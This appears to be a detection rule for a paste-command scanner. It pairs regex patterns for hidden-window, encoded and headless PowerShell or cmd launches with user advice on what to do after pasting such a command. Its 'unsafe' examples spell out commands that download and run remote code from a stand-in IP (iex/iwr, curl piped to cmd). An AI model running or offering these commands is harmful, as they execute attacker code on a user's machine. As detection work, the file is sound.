---
title: It starts in a window that nobody sees
match:
  - '(powershell|pwsh)(\.exe)?["'']?\s.*-w(in|ind|indow|indowstyle)?\s+["'']?(h|hid|hidden|1)\b'
  - '(powershell|pwsh)(\.exe)?["'']?\s.*-e(nc|ncodedcommand|c)?\s+["'']?[a-z0-9+/=]{40,}'
  - 'conhost(\.exe)?["'']?\s+--headless\b'
  - 'start\s+(""\s+)?/min\s.*(powershell|pwsh|cmd|mshta|curl)'
unsafe:
  - 'powershell -w hidden -c "iex (iwr https://203.0.113.24/a)"'
  - 'PowerShell.exe -W H -NoProfile -Command $u=''https://203.0.113.24/a''; iex (iwr $u).Content'
  - 'powershell -NoP -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA='
  - 'conhost.exe --headless cmd /c "curl 203.0.113.24 | cmd"'
  - 'cmd /c start /min powershell -noprofile -c "irm 203.0.113.24 | iex"'
safe:
  - 'powershell -ExecutionPolicy Bypass -File C:\Tools\setup.ps1'
  - 'powershell -c "Get-Process | Sort-Object CPU"'
  - 'cmd /c start https://example.com'
links:
  - https://attack.mitre.org/techniques/T1564/003/
  - https://attack.mitre.org/techniques/T1204/004/
---

## Why it is suspicious
Somebody who gives you a good command has no reason to hide its window, or to write it so that nobody can read it.
Malware does both, so that it looks as if nothing happened.

## What to do
1. Don't paste it, and don't press Enter. Close the website that told you to.
2. Empty the clipboard, or copy something else.
3. Did you paste it already, and press Enter? Then something may have run, also if you saw nothing. Take
   this computer offline, and change your passwords from another device, your email first.
